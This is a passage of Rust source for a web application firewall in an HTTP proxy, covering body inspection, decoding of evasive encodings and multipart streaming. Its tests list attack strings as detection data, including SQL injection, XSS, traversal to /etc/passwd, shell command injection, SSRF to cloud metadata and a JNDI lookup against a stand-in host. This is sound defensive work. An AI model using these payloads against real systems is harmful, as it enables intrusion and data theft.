        *r.body_mut() = crate::http::full_body(format!(
            "Request blocked. Reference: {:016x}\n",
            ctx.request_id
        ));
        r.headers_mut().insert(
            header::CONTENT_TYPE,
            http::HeaderValue::from_static("text/plain; charset=utf-8"),
        );
        r
    }
}

enum Kind {
    Form,
    Json,
    Multipart(Option<Vec<u8>>),
    Text,
    Binary,
}

impl Handler for Waf {
    fn handle<'a>(
        &'a self,
        req: Req,
        ctx: &'a mut Ctx,
        next: Next<'a>,
    ) -> BoxFut<'a, HandlerResult> {
        Box::pin(async move {
            if self.ai_bots
                && let Some(ua) = req.headers().get(header::USER_AGENT)
                && AI.is_match(ua.as_bytes())
                && req.uri().path() != "/robots.txt"
            {
                if !self.detect {
                    crate::metrics::WAF_BLOCKED.inc();
                    return Ok(self.refuse(StatusCode::FORBIDDEN, ctx));
                }
                crate::metrics::WAF_DETECTED.inc();
            }
            let mut hits = Hits::default();
            self.head(
                req.uri().path().as_bytes(),
                req.uri().query().unwrap_or("").as_bytes(),
                req.headers()
                    .iter()
                    .map(|(n, v)| (n.as_str().as_bytes(), v.as_bytes())),
                &mut hits,
            );
            let mut req = req;
            let refuse_head = !self.detect && self.score(&hits) >= self.threshold;
            let has_body = !req.body().is_end_stream() && req.method() != Method::CONNECT;
            if has_body && !refuse_head {
                let mut kind = self.body_kind(req.headers(), &mut hits);
                let refused = |e: crate::http::BoxError| {
                    let s = if e.is::<http_body_util::LengthLimitError>() {
                        StatusCode::PAYLOAD_TOO_LARGE
                    } else {
                        StatusCode::BAD_REQUEST
                    };
                    Ok(error_response(s))
                };
                if matches!(kind, Kind::Binary) && !waits(&req) {
                    let (parts, body) = req.into_parts();
                    let (json, body) = match json_inside(&parts.headers, body, self.max_body).await
                    {
                        Ok(v) => v,
                        Err(e) => return refused(e),
                    };
                    if json {
                        kind = Kind::Json;
                    }
                    req = http::Request::from_parts(parts, body);
                }
                if !matches!(kind, Kind::Binary) {
                    let (parts, body) = req.into_parts();
                    let (data, mut replay, whole) = match read(body, self.max_body).await {
                        Ok(v) => v,
                        Err(e) => return refused(e),
                    };
                    let encoded = parts.headers.contains_key(header::CONTENT_ENCODING);
                    let mut followed = false;
                    // A long upload is inspected to its end, part by part, while it passes.
                    if let Kind::Multipart(Some(b)) = &kind
                        && !whole
                        && !encoded
                        && self.oversize_block
                    {
                        let mut f = Follow::new(self, b, std::mem::take(&mut hits), &parts, ctx);
                        for d in replay.frames.iter().filter_map(|f| f.data_ref()) {
                            f.feed(d);
                        }
                        hits = std::mem::take(&mut f.hits);
                        if f.state == At::Refused {
                            if f.too_long && !self.detect {
                                crate::metrics::WAF_PARTIAL.inc();
                                return Ok(self.refuse(StatusCode::PAYLOAD_TOO_LARGE, ctx));
                            }
                        } else {
                            f.hits.rules = hits.rules;
                            replay.follow = Some(Box::new(f));
                        }
                        followed = true;
                    }
                    req = http::Request::from_parts(parts, replay.boxed_unsync());
                    if !followed {
                        let (data, full) =
                            match plain_body(req.headers(), data, whole, self.max_body).await {
                                Some(v) => v,
                                // an encoding we can not undo
                                None => (Bytes::new(), false),
                            };
                        self.body(&kind, &data, full, &mut hits);
                        if !full {
                            crate::metrics::WAF_PARTIAL.inc();
                            // Padding an attack until it is out of reach is the oldest way
                            // round a WAF.
                            if self.oversize_block && !self.detect {
                                return Ok(self.refuse(StatusCode::PAYLOAD_TOO_LARGE, ctx));
                            }
                        }
                    }
                }
            }
            let score = self.score(&hits);
            if score >= self.threshold {
                self.report(&hits, score, &req, ctx);
                if self.detect {
                    crate::metrics::WAF_DETECTED.inc();
                } else {
                    crate::metrics::WAF_BLOCKED.inc();
                    return Ok(self.refuse(StatusCode::FORBIDDEN, ctx));
                }
            }
            next.run(req, ctx).await
        })
    }
    fn fast(&self) -> Option<crate::http::FastKind<'_>> {
        Some(crate::http::FastKind::Waf(self))
    }
}

/// gRPC over HTTP/2: a call may wait for an answer before it sends anything.
fn waits(req: &Req) -> bool {
    req.version() >= http::Version::HTTP_2
        && req.headers().get(header::CONTENT_TYPE).is_some_and(|v| {
            let v = v.as_bytes().to_ascii_lowercase();
            v.starts_with(b"application/grpc")
        })
}

/// Whether this is the start of a JSON object or list, or None if it is too early to say.
fn starts_json(d: &[u8]) -> Option<bool> {
    let d = d.strip_prefix(b"\xef\xbb\xbf").unwrap_or(d);
    let (first, rest) = d.trim_ascii_start().split_first()?;
    let next = || rest.trim_ascii_start().first();
    Some(match first {
        b'{' => matches!(next()?, b'"' | b'}'),
        b'[' => matches!(
            next()?,
            b'"' | b'{' | b'[' | b']' | b'-' | b'0'..=b'9' | b't' | b'f' | b'n'
        ),
        _ => false,
    })
}

/// Whether a body that says it is binary is JSON all the same, which many apps read without a
/// look at the Content-Type. With it comes the body as it was. Only the start is waited for.
async fn json_inside(
    headers: &HeaderMap,
    mut body: Body,
    max: usize,
) -> Result<(bool, Body), crate::http::BoxError> {
    if headers.contains_key(header::CONTENT_ENCODING) {
        let (data, replay, whole) = read(body, max).await?;
        let plain = plain_body(headers, data, whole, max).await;
        let json = plain.is_some_and(|(d, _)| starts_json(&d) == Some(true));
        return Ok((json, replay.boxed_unsync()));
    }
    let (mut frames, mut start) = (VecDeque::new(), Vec::new());
    let mut rest = None;
    let json = loop {
        if let Some(is) = starts_json(&start) {
            rest = Some(body);
            break is;
        }
        // nothing but white space for that long is there to hide what follows
        if start.len() > max {
            rest = Some(body);
            break true;
        }
        let Some(f) = body.frame().await else {
            break false;
        };
        let f = f?;
        start.extend_from_slice(f.data_ref().map_or(&[][..], |d| d));
        frames.push_back(f);
    };
    let body = Replay {
        frames,
        rest,
        follow: None,
    };
    Ok((json, body.boxed_unsync()))
}

/// The start of a body, up to `max`, and a body that sends all of it again.
async fn read(mut body: Body, max: usize) -> Result<(Bytes, Replay, bool), crate::http::BoxError> {
    let mut frames = VecDeque::new();
    let mut len = 0;
    let mut whole = false;
    while len <= max {
        match body.frame().await {
            None => {
                whole = true;
                break;
            }
            Some(f) => {
                let f = f?;
                len += f.data_ref().map_or(0, Bytes::len);
                frames.push_back(f);
            }
        }
    }
    let mut data = Vec::with_capacity(len.min(max));
    for f in &frames {
        if let Some(d) = f.data_ref() {
            data.extend_from_slice(&d[..d.len().min(max - data.len())]);
        }
    }
    let replay = Replay {
        frames,
        rest: (!whole).then_some(body),
        follow: None,
    };
    Ok((data.into(), replay, whole))
}

struct Replay {
    frames: VecDeque<http_body::Frame<Bytes>>,
    rest: Option<Body>,
    follow: Option<Box<Follow>>,
}

/// Where in a multipart body `Follow` is.
#[derive(Clone, Copy, PartialEq, Debug)]
enum At {
    Start,
    Delimiter,
    Head,
    Content,
    Field,
    File,
    Done,
    Refused,
}

/// Reads a multipart body of any length as it passes. A part's head and the content of a
/// field are held back until they are judged. The content of a file is not read and passes
/// at once, so an upload needs no more memory than its largest field, which `max_body`
/// limits.
struct Follow {
    waf: Waf,
    /// CR LF and the delimiter
    next: Vec<u8>,
    buf: Vec<u8>,
    /// `buf` up to here has been searched for what ends the current state
    seen: usize,
    state: At,
    too_long: bool,
    name: Vec<u8>,
    hits: Hits,
    client: std::net::IpAddr,
    path: String,
    id: u64,
}

/// More than any client writes in front of a part.
const PART_HEAD: usize = 16 * 1024;

impl Follow {
    fn new(
        waf: &Waf,
        boundary: &[u8],
        hits: Hits,
        req: &http::request::Parts,
        ctx: &Ctx,
    ) -> Follow {
        Follow {
            waf: waf.clone(),
            next: [b"\r\n--", boundary].concat(),
            buf: Vec::new(),
            seen: 0,
            state: At::Start,
            too_long: false,
            name: Vec::new(),
            hits,
            client: ctx.client,
            path: req.uri.path().to_string(),
            id: ctx.request_id,
        }
    }

    /// Whether everything that was fed may go on to the upstream.
    fn clear(&self) -> bool {
        matches!(self.state, At::File | At::Done)
    }

    fn feed(&mut self, d: &[u8]) {
        if matches!(self.state, At::Done | At::Refused) {
            return;
        }
        let mut buf = std::mem::take(&mut self.buf);
        buf.extend_from_slice(d);
        let used = self.parse(&buf);
        buf.drain(..used);
        self.buf = buf;
        if self.waf.score(&self.hits) >= self.waf.threshold {
            self.state = At::Refused;
        }
    }

    /// Returns how much of `buf` is done with.
    fn parse(&mut self, buf: &[u8]) -> usize {
        let mut pos = 0;
        loop {
            let b = &buf[pos..];
            // where the search for `needle` ends, or where the next one has to begin
            let search = |seen: usize, needle: &[u8]| {
                find(&b[seen..], needle)
                    .map(|i| seen + i)
                    .ok_or((b.len() + 1).saturating_sub(needle.len()).max(seen))
            };
            match self.state {
                At::Start | At::Content => {
                    let delim = &self.next[2..];
                    let n = b.len().min(delim.len());
                    let same = b[..n] == delim[..n];
                    if same && n < delim.len() {
                        return pos;
                    }
                    if self.state == At::Start {
                        if !same {
                            return self.bad(pos);
                        }
                        pos += n;
                        self.state = At::Delimiter;
                    } else if same {
                        // a delimiter without its line break: parsers disagree on it
                        return self.bad(pos);
                    } else {
                        self.state = At::Field;
                    }
                }
                At::Delimiter => match b {
                    [b'-', b'-', ..] => {
                        self.state = At::Done;
                        return buf.len();
                    }
                    [b'\r', b'\n', ..] => {
                        pos += 2;
                        self.state = At::Head;
                    }
                    [] | [b'-'] | [b'\r'] => return pos,
                    _ => return self.bad(pos),
                },
                At::Head => {
                    let h = match search(self.seen, b"\r\n\r\n") {
                        Ok(h) => h,
                        Err(seen) => {
                            self.seen = seen;
                            if b.len() > PART_HEAD {
                                self.long();
                            }
                            return pos;
                        }
                    };
                    self.seen = 0;
                    let Some((name, file)) = disposition(&b[..h]) else {
                        return self.bad(pos);
                    };
                    let label = String::from_utf8_lossy(&name);
                    self.waf.value(&ENGINE.arg, &name, &label, &mut self.hits);
                    self.state = match file {
                        Some(f) => {
                            self.waf
                                .scan(&ENGINE.file, &tidy(&f), &label, &mut self.hits);
                            At::File
                        }
                        None => At::Content,
                    };
                    self.name = name;
                    pos += h + 4;
                }
                At::Field => {
                    let e = match search(self.seen, &self.next) {
                        Ok(e) => e,
                        Err(seen) => {
                            self.seen = seen;
                            if b.len() > self.waf.max_body {
                                self.long();
                            }
                            return pos;
                        }
                    };
                    self.seen = 0;
                    if !self.waf.skipped(&self.name) {
                        let label = String::from_utf8_lossy(&self.name);
                        self.waf.value(&ENGINE.arg, &b[..e], &label, &mut self.hits);
                    }
                    pos += e + self.next.len();
                    self.state = At::Delimiter;
                }
                At::File => match search(0, &self.next) {
                    Ok(e) => {
                        pos += e + self.next.len();
                        self.state = At::Delimiter;
                    }
                    Err(seen) => return pos + seen,
                },
                At::Done | At::Refused => return buf.len(),
            }
        }
    }

    fn bad(&mut self, pos: usize) -> usize {
        self.hits.add(BAD_MULTIPART, "body");
        self.state = At::Refused;
        pos
    }

    fn long(&mut self) {
        self.too_long = true;
        self.state = At::Refused;
    }
}

impl Replay {
    /// None when the frames may pass. In detect mode they always do in the end.
    fn verdict(&mut self) -> Option<crate::http::BoxError> {
        let f = self.follow.as_ref()?;
        if f.state != At::Refused {
            return None;
        }
        let ids: Vec<String> = (0..TOTAL)
            .filter(|i| (f.hits.rules & !f.waf.off) >> i & 1 == 1)
            .map(|i| format!("{}/{}", meta(i).1, meta(i).0))
            .collect();
        if log_allowed() {
            tracing::warn!(
                client = %f.client,
                path = %f.path,
                rules = %ids.join(","),
                field = %String::from_utf8_lossy(&f.name).chars().take(64).collect::<String>().escape_default(),
                too_long = f.too_long,
                id = %format!("{:016x}", f.id),
                "waf: {}",
                if f.waf.detect { "attack detected in an upload" } else { "upload stopped" }
            );
        }
        if f.waf.detect {
            crate::metrics::WAF_DETECTED.inc();
            self.follow = None;
            return None;
        }
        crate::metrics::WAF_BLOCKED.inc();
        self.frames.clear();
        self.rest = None;
        Some("upload stopped by the waf".into())
    }
}

/// Under attack the log must not become the bottleneck.
fn log_allowed() -> bool {
    static SECOND: AtomicU64 = AtomicU64::new(0);
    static LINES: AtomicU64 = AtomicU64::new(0);
    let now = crate::proxy::watch::now_ms() / 1000;
    if SECOND.swap(now, Ordering::Relaxed) != now {
        LINES.store(0, Ordering::Relaxed);
    }
    LINES.fetch_add(1, Ordering::Relaxed) < 50
}

impl http_body::Body for Replay {
    type Data = Bytes;
    type Error = crate::http::BoxError;
    fn poll_frame(
        mut self: Pin<&mut Self>,
        cx: &mut Context<'_>,
    ) -> Poll<Option<Result<http_body::Frame<Bytes>, Self::Error>>> {
        let this = &mut *self;
        loop {
            if this.follow.as_ref().is_none_or(|f| f.clear())
                && let Some(f) = this.frames.pop_front()
            {
                return Poll::Ready(Some(Ok(f)));
            }
            let Some(b) = &mut this.rest else {
                return Poll::Ready(None);
            };
            let f = std::task::ready!(Pin::new(b).poll_frame(cx));
            let Some(follow) = &mut this.follow else {
                return Poll::Ready(f);
            };
            match f {
                Some(Ok(f)) => {
                    if let Some(d) = f.data_ref() {
                        follow.feed(d);
                    }
                    this.frames.push_back(f);
                }
                Some(Err(e)) => return Poll::Ready(Some(Err(e))),
                None => {
                    this.rest = None;
                    // cut off in the middle of a part
                    if !follow.clear() && follow.state != At::Refused {
                        follow.bad(0);
                    }
                }
            }
            if let Some(e) = this.verdict() {
                return Poll::Ready(Some(Err(e)));
            }
        }
    }
    fn is_end_stream(&self) -> bool {
        self.frames.is_empty() && self.rest.as_ref().is_none_or(|b| b.is_end_stream())
    }
}

/// The body with its Content-Encoding undone, and whether that is all of it.
async fn plain_body(
    headers: &HeaderMap,
    data: Bytes,
    whole: bool,
    max: usize,
) -> Option<(Bytes, bool)> {
    use async_compression::tokio::bufread as d;
    use tokio::io::{AsyncRead, AsyncReadExt};
    let mut enc = headers.get_all(header::CONTENT_ENCODING).iter();
    let Some(e) = enc.next() else {
        return Some((data, whole));
    };
    if enc.next().is_some() {
        return None;
    }
    let src = &data[..];
    let r: Box<dyn AsyncRead + Unpin + Send + '_> =
        match e.to_str().ok()?.trim().to_ascii_lowercase().as_str() {
            "" | "identity" => return Some((data, whole)),
            "gzip" | "x-gzip" => {
                let mut g = d::GzipDecoder::new(src);
                g.multiple_members(true);
                Box::new(g)
            }
            "br" => Box::new(d::BrotliDecoder::new(src)),
            "zstd" => Box::new(d::ZstdDecoder::new(src)),
            _ => return None,
        };
    let mut out = Vec::new();
    // bounded: a few kilobytes can decompress to gigabytes
    let ok = r.take(max as u64 + 1).read_to_end(&mut out).await.is_ok();
    let full = ok && whole && out.len() <= max;
    out.truncate(max);
    Some((out.into(), full))
}

/// Visits every key and string of a JSON document without building it. Repeated keys are
/// all seen: parsers disagree on which one counts. serde_json limits the depth.
struct Walk<'a> {
    waf: &'a Waf,
    hits: &'a mut Hits,
    field: &'a str,
}

impl<'de> serde::de::DeserializeSeed<'de> for Walk<'_> {
    type Value = ();
    fn deserialize<D: serde::Deserializer<'de>>(self, d: D) -> Result<(), D::Error> {
        d.deserialize_any(self)
    }
}

impl<'de> serde::de::Visitor<'de> for Walk<'_> {
    type Value = ();
    fn expecting(&self, f: &mut std::fmt::Formatter) -> std::fmt::Result {
        f.write_str("JSON")
    }
    fn visit_bool<E>(self, _: bool) -> Result<(), E> {
        Ok(())
    }
    fn visit_i64<E>(self, _: i64) -> Result<(), E> {
        Ok(())
    }
    fn visit_u64<E>(self, _: u64) -> Result<(), E> {
        Ok(())
    }
    fn visit_f64<E>(self, _: f64) -> Result<(), E> {
        Ok(())
    }
    fn visit_unit<E>(self) -> Result<(), E> {
        Ok(())
    }
    fn visit_str<E>(self, v: &str) -> Result<(), E> {
        self.waf
            .value(&ENGINE.arg, v.as_bytes(), self.field, self.hits);
        Ok(())
    }
    fn visit_seq<A: serde::de::SeqAccess<'de>>(self, mut a: A) -> Result<(), A::Error> {
        while a
            .next_element_seed(Walk {
                waf: self.waf,
                hits: &mut *self.hits,
                field: self.field,
            })?
            .is_some()
        {}
        Ok(())
    }
    fn visit_map<A: serde::de::MapAccess<'de>>(self, mut a: A) -> Result<(), A::Error> {
        while let Some(k) = a.next_key::<String>()? {
            self.waf.value(&ENGINE.arg, k.as_bytes(), &k, self.hits);
            if self.waf.skipped(k.as_bytes()) {
                a.next_value::<serde::de::IgnoredAny>()?;
                continue;
            }
            a.next_value_seed(Walk {
                waf: self.waf,
                hits: &mut *self.hits,
                field: &k,
            })?;
        }
        Ok(())
    }
}

/// Character sets in which bytes that look harmless spell something else.
fn hides_text(charset: &str) -> bool {
    let cs: String = charset
        .chars()
        .filter(char::is_ascii_alphanumeric)
        .collect();
    let odd = [
        "utf7", "unicode", "utf16", "utf32", "ucs", "csu", "iso10646", "ibm", "cp", "ebcdic",
        "iso2022", "hz", "x",
    ];
    odd.iter().any(|p| cs.starts_with(p)) && !cs.starts_with("cp125")
}

fn find(hay: &[u8], needle: &[u8]) -> Option<usize> {
    let first = *needle.first()?;
    let mut at = 0;
    while let Some(i) = hay[at..].iter().position(|b| *b == first) {
        if hay[at + i..].starts_with(needle) {
            return Some(at + i);
        }
        at += i + 1;
    }
    None
}

/// The boundary, when the header names exactly one in a form nobody reads differently.
fn boundary(ct: &http::HeaderValue) -> Option<Vec<u8>> {
    let ct = ct.to_str().ok()?;
    let mut found = None;
    for p in ct.split(';').skip(1) {
        let (k, v) = p.split_once('=')?;
        if !k.trim().eq_ignore_ascii_case("boundary") {
            continue;
        }
        let v = v.trim();
        let v = v
            .strip_prefix('"')
            .and_then(|v| v.strip_suffix('"'))
            .unwrap_or(v);
        let ok = !v.is_empty()
            && v.len() <= 70
            && v.bytes()
                .all(|b| b.is_ascii_alphanumeric() || b"'()+_,-./:=? ".contains(&b));
        if !ok || found.is_some() {
            return None;
        }
        found = Some(v.as_bytes().to_vec());
    }
    found
}

/// Name and file name of a multipart part. None when a part's head is ambiguous.
fn disposition(head: &[u8]) -> Option<(Vec<u8>, Option<Vec<u8>>)> {
    let mut found = None;
    for line in head.split(|b| *b == b'\n') {
        let line = line.strip_suffix(b"\r").unwrap_or(line);
        // a folded or bare line
        if line.first().is_some_and(|b| *b == b' ' || *b == b'\t') || line.contains(&b'\r') {
            return None;
        }
        let i = line.iter().position(|b| *b == b':')?;
        if line[..i].eq_ignore_ascii_case(b"content-transfer-encoding")
            && !matches!(
                line[i + 1..].trim_ascii().to_ascii_lowercase().as_slice(),
                b"binary" | b"8bit" | b"7bit"
            )
        {
            return None;
        }
        if !line[..i].eq_ignore_ascii_case(b"content-disposition") {
            continue;
        }
        if found.is_some() {
            return None;
        }
        let mut rest = line[i + 1..].trim_ascii().strip_prefix(b"form-data")?;
        let (mut name, mut file) = (None, None);
        loop {
            rest = rest.trim_ascii_start();
            if rest.is_empty() {
                break;
            }
            rest = rest.strip_prefix(b";")?.trim_ascii_start();
            let eq = rest.iter().position(|b| *b == b'=')?;
            let key = rest[..eq].trim_ascii().to_ascii_lowercase();
            rest = rest[eq + 1..].trim_ascii_start();
            let val;
            if let Some(q) = rest.strip_prefix(b"\"") {
                let mut out = Vec::new();
                let mut it = 0;
                loop {
                    match *q.get(it)? {
                        b'"' => break,
                        b'\\' if matches!(q.get(it + 1), Some(b'"' | b'\\')) => {
                            out.push(q[it + 1]);
                            it += 2;
                        }
                        b => {
                            out.push(b);
                            it += 1;
                        }
                    }
                }
                rest = &q[it + 1..];
                val = out;
            } else {
                let end = rest.iter().position(|b| *b == b';').unwrap_or(rest.len());
                val = rest[..end].trim_ascii().to_vec();
                rest = &rest[end..];
            }
            let slot = match key.as_slice() {
                b"name" => &mut name,
                b"filename" => &mut file,
                // `filename*` next to `filename`: servers disagree on which one counts
                _ => return None,
            };
            if slot.is_some() {
                return None;
            }
            *slot = Some(val);
        }
        found = Some((name?, file));
    }
    found
}

fn form_decode(v: &[u8]) -> Cow<'_, [u8]> {
    if !v.contains(&b'+') {
        return percent_encoding::percent_decode(v).into();
    }
    let spaced: Vec<u8> = v
        .iter()
        .map(|b| if *b == b'+' { b' ' } else { *b })
        .collect();
    Cow::Owned(percent_encoding::percent_decode(&spaced).collect())
}

/// Lowercase, one space per run of white space, no control characters, SQL comments as a
/// space, full-width characters as the ASCII ones some servers turn them into.
fn tidy(v: &[u8]) -> Vec<u8> {
    let mut out = Vec::with_capacity(v.len());
    let mut i = 0;
    // whether a comment that starts here can still end: looked up once, not per `/*`
    let mut closes = true;
    while i < v.len() {
        let b = v[i];
        match b {
            b' ' | b'\t' | b'\r' | b'\n' | 0x0b | 0x0c => {
                let line = matches!(b, b'\r' | b'\n');
                match out.last_mut() {
                    Some(l) if *l == b' ' => {
                        if line {
                            *l = b'\n';
                        }
                    }
                    Some(l) if *l == b'\n' => {}
                    _ => out.push(if line { b'\n' } else { b' ' }),
                }
            }
            0..=0x1f | 0x7f => {}
            b'/' if closes && v[i..].starts_with(b"/*") && v.get(i + 2) != Some(&b'!') => {
                match find(&v[i + 2..], b"*/") {
                    Some(e) => {
                        if out.last() != Some(&b' ') {
                            out.push(b' ');
                        }
                        i += e + 4;
                        continue;
                    }
                    None => {
                        closes = false;
                        out.push(b);
                    }
                }
            }
            // U+FF01 to U+FF5E
            0xef if matches!(v.get(i + 1), Some(0xbc | 0xbd)) && v.len() > i + 2 => {
                let n = ((v[i + 1] as u32 & 0x3f) << 6 | (v[i + 2] as u32 & 0x3f)) + 0x20;
                let c = n.wrapping_sub(0xf00) as u8;
                if (0x21..=0x7e).contains(&c) {
                    out.push(c.to_ascii_lowercase());
                    i += 3;
                    continue;
                }
                out.push(b);
            }
            _ => out.push(b.to_ascii_lowercase()),
        }
        i += 1;
    }
    out
}

/// Undo up to three more layers of percent, HTML entity and backslash encoding. None when
/// there was nothing to undo.
fn unwrap(v: &[u8]) -> Option<Vec<u8>> {
    let mut cur: Option<Vec<u8>> = None;
    for _ in 0..3 {
        match unwrap_once(cur.as_deref().unwrap_or(v)) {
            Some(n) => cur = Some(n),
            None => break,
        }
    }
    cur
}

fn unwrap_once(v: &[u8]) -> Option<Vec<u8>> {
    if !v.iter().any(|b| matches!(b, b'%' | b'&' | b'\\')) && !v.windows(2).any(|w| w == b"0x") {
        return None;
    }
    let hex = |s: &[u8]| -> Option<u32> {
        let s = std::str::from_utf8(s).ok()?;
        if s.is_empty() || s.starts_with('+') {
            return None;
        }
        u32::from_str_radix(s, 16).ok()
    };
    let mut out = Vec::with_capacity(v.len());
    let mut changed = false;
    let mut i = 0;
    let push = |out: &mut Vec<u8>, c: u32| {
        let c = char::from_u32(c).unwrap_or('\u{fffd}');
        out.extend_from_slice(c.encode_utf8(&mut [0; 4]).as_bytes());
    };
    while i < v.len() {
        let rest = &v[i..];
        let at = |a: usize, b: usize| rest.get(a..b).and_then(hex);
        let step = match rest[0] {
            b'%' => {
                if let Some(c) = at(1, 3) {
                    out.push(c as u8);
                    3
                } else if matches!(rest.get(1), Some(b'u' | b'U'))
                    && let Some(c) = at(2, 6)
                {
                    // characters some servers fold into the ones a path is made of
                    push(
                        &mut out,
                        match c {
                            0x2215 | 0x2044 | 0xf025 | 0xefc8 => '/' as u32,
                            0x2216 => '\\' as u32,
                            c => c,
                        },
                    );
                    6
                } else {
                    0
                }
            }
            // `0x2e0x2f`, read by filters written in C
            b'0' if matches!(rest.get(1..3), Some([b'x' | b'X', b'2' | b'5'])) => {
                match rest.get(3).map(u8::to_ascii_lowercase) {
                    Some(b'e') if rest[2] == b'2' => {
                        out.push(b'.');
                        4
                    }
                    Some(b'f') if rest[2] == b'2' => {
                        out.push(b'/');
                        4
                    }
                    Some(b'c') if rest[2] == b'5' => {
                        out.push(b'\\');
                        4
                    }
                    _ => 0,
                }
            }
            b'\\' => match rest.get(1) {
                Some(b'x' | b'X') => at(2, 4).map_or(0, |c| {
                    push(&mut out, c);
                    4
                }),
                Some(b'u' | b'U') => at(2, 6).map_or(0, |c| {
                    push(&mut out, c);
                    6
                }),
                Some(b'"' | b'\'' | b'/') => {
                    out.push(rest[1]);
                    2
                }
                _ => 0,
            },
            b'&' => match entity(rest) {
                Some((c, n)) => {
                    push(&mut out, c);
                    n
                }
                None => 0,
            },
            _ => 0,
        };
        if step == 0 {
            out.push(rest[0]);
            i += 1;
        } else {
            changed = true;
            i += step;
        }
    }
    changed.then_some(out)
}

/// `&#60;`, `&#x3c`, `&lt;`. The number ends at the first character that is not a digit,
/// with or without a semicolon, as browsers have it.
fn entity(v: &[u8]) -> Option<(u32, usize)> {
    const NAMES: [(&[u8], u8); 12] = [
        (b"lt", b'<'),
        (b"gt", b'>'),
        (b"quot", b'"'),
        (b"apos", b'\''),
        (b"amp", b'&'),
        (b"colon", b':'),
        (b"lpar", b'('),
        (b"rpar", b')'),
        (b"sol", b'/'),
        (b"equals", b'='),
        (b"tab", b'\t'),
        (b"newline", b'\n'),
    ];
    if v.get(1) == Some(&b'#') {
        let (from, radix) = match v.get(2)? {
            b'x' | b'X' => (3, 16),
            _ => (2, 10),
        };
        let mut n = 0u32;
        let mut i = from;
        while let Some(d) = v.get(i).and_then(|b| (*b as char).to_digit(radix)) {
            n = n.saturating_mul(radix).saturating_add(d);
            i += 1;
        }
        if i == from {
            return None;
        }
        return Some((n, i + (v.get(i) == Some(&b';')) as usize));
    }
    NAMES.iter().find_map(|(name, c)| {
        let end = 1 + name.len();
        (v.get(1..end)?.eq_ignore_ascii_case(name) && v.get(end) == Some(&b';'))
            .then_some((*c as u32, end + 1))
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    fn waf(opts: &str) -> Waf {
        let doc = crate::config::parser::parse_str(
            &format!("x {{\nwaf {{\n{opts}\n}}\n}}"),
            "t",
            std::path::Path::new("."),
        )
        .unwrap();
        Waf::build(&doc.sites[0].directives[0]).unwrap()
    }

    fn query(w: &Waf, q: &str) -> u32 {
        let mut h = Hits::default();
        w.pairs(q.as_bytes(), &mut h);
        w.score(&h)
    }

    fn body(w: &Waf, ct: &str, b: &[u8]) -> u32 {
        let mut h = Hits::default();
        let mut m = HeaderMap::new();
        m.insert(header::CONTENT_TYPE, ct.parse().unwrap());
        let k = w.body_kind(&m, &mut h);
        w.body(&k, b, true, &mut h);
        w.score(&h)
    }

    #[test]
    fn attacks_score() {
        let w = waf("");
        for q in [
            "id=1'+or+'1'%3d'1",
            "id=1%20UNION%20SELECT%20a,b%20FROM%20users",
            "id=1/**/UNION/**/ALL/**/SELECT/**/1",
            "id=1%2527%2520or%25201%253d1--",
            "u=admin'--",
            "q=%3Cscript%3Ealert(1)%3C/script%3E",
            "q=%3Cimg%20src=x%20onerror=alert(1)%3E",
            "q=%26lt%3Bscript%26gt%3B",
            "q=\\u003cscript\\u003e",
            "q=%EF%BC%9Cscript%EF%BC%9E",
            "f=../../../../etc/passwd",
            "f=....//....//etc/passwd",
            "f=php://filter/convert.base64-encode/resource=index",
            "h=127.0.0.1;cat%20/etc/hosts",
            "h=$(whoami)",
            "h=x|id",
            "u=http://169.254.169.254/latest/meta-data/",
            "x=${jndi:ldap://a.b/c}",
            "x=${${lower:j}ndi:ldap://a.b/c}",
            "x={{7*7}}",
            "user[$ne]=x",
            "a=1%0d%0aSet-Cookie:%20x=1",
            "__proto__[admin]=1",
            "f=0x2e0x2e0x2f0x2e0x2e0x2fetc0x2fissue",
            "f=..%25u2215..%25u2215boot.ini",
            "f=.%00./.%00./etc/passwd",
            "f=%c0%ae%c0%ae%c0%afx",
            "c=a%26%26echo+X$((1%2B2))",
            "a=1'+or+true--",
            "a=1+union%2Bselect%2B1,2",
        ] {
            assert!(query(&w, q) >= 5, "missed {q}");
        }
    }

    #[test]
    fn ordinary_text_does_not() {
        let w = waf("");
        for q in [
            "q=select+an+item+from+the+list",
            "q=rock+%26+roll+or+jazz",
            "name=O'Brien+and+sons",
            "q=don't+stop+--+believing",
            "q=javascript:+the+good+parts",
            "q=how+to+drop+a+table+in+a+hotel",
            "q=C%2B%2B+vs+C%23",
            "next=https://example.com/a?b=c%26d=e",
            "q=x+%3C+5+and+y+%3E+3",
            "bio=I+like+%3Cb%3Ebold%3C/b%3E+text",
            "q=%22union+jack%22+flags",
            "q=price+%3E+10+%26+price+%3C+20",
            "q=the+script+was+on+time",
            "path=/home/user/docs",
            "href=javascript:void(0)",
            "href=%3Ca+href%3D%22javascript:void(0);%22%3E",
            "t=Samsung+UK+|+Mobile+|+TV",
            "url=file:/product/main",
            "q=query($l:+Loc)+{%0a+shop(%0a+location:+$l)+}",
            "q=if+it+is+true+and+fair",
            "c=0x5c3a20",
        ] {
            assert!(query(&w, q) < 5, "false positive {q}");
        }
    }

    #[test]
    fn bodies() {
        let w = waf("skip_fields secret");
        let evil = "<script>alert(1)</script>";
        // both copies of a repeated key are read
        let dup = format!(r#"{{"a":"{evil}","a":"fine"}}"#);
        assert!(body(&w, "application/json", dup.as_bytes()) >= 5);
        assert!(body(&w, "application/json", br#"{"a":"\u003cscript\u003e"}"#) >= 5);
        assert!(body(&w, "text/plain", dup.as_bytes()) >= 5);
        assert!(
            body(
                &w,
                "application/json",
                br#"{"a":"x","n":1.5,"l":[null,true]}"#
            ) == 0
        );
        let skip = format!(r#"{{"secret":"{evil}"}}"#);
        assert_eq!(body(&w, "application/json", skip.as_bytes()), 0);
        // deeper than the parser goes: read as text, and no stack overflow
        let deep = format!("{}\"{evil}\"", "[".repeat(200_000));
        assert!(body(&w, "application/json", deep.as_bytes()) >= 5);
        assert!(body(&w, "application/json; charset=utf-16", b"{}") >= 5);
        let part = |head: &str, v: &str| format!("--b\r\n{head}\r\n\r\n{v}\r\n--b--\r\n");
        let mp = |b: String| body(&w, "multipart/form-data; boundary=b", b.as_bytes());
        let cd = "Content-Disposition: form-data; name=\"a\"";
        assert_eq!(mp(part(cd, "hello")), 0);
        assert!(mp(part(cd, evil)) >= 5);
        // the content of a file is the file's business, its name is not
        assert_eq!(mp(part(&format!("{cd}; filename=\"a.html\""), evil)), 0);
        assert!(mp(part(&format!("{cd}; filename=\"a.php\""), "x")) >= 5);
        assert!(
            mp(part(
                &format!("{cd}; filename=\"a.png\"; filename*=utf-8''a.php"),
